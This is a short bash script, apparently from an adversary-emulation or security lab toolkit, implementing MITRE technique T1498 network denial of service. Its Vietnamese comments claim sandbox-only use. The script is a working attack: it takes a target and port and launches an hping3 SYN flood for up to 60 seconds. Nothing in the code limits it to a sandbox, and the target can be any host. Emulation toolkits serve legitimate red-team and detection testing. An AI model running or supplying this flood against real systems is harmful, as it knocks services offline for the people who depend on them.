#!/bin/bash
# T1498 Network DoS (giới hạn thời gian, chỉ trong sandbox). --target --port --seconds
source "$(dirname "$0")/_lib.sh"; parse_args "$@"; require ARG_target
secs="${ARG_seconds:-15}"; (( secs > 60 )) && secs=60   # trần an toàn
log "hping3 SYN flood $ARG_target:${ARG_port:-80} trong ${secs}s"
# --faster thay vì --flood để không ăn hết CPU host (container đã bị giới hạn cpus)
timeout "$secs" hping3 -S --faster -p "${ARG_port:-80}" "$ARG_target" || true
log "done"
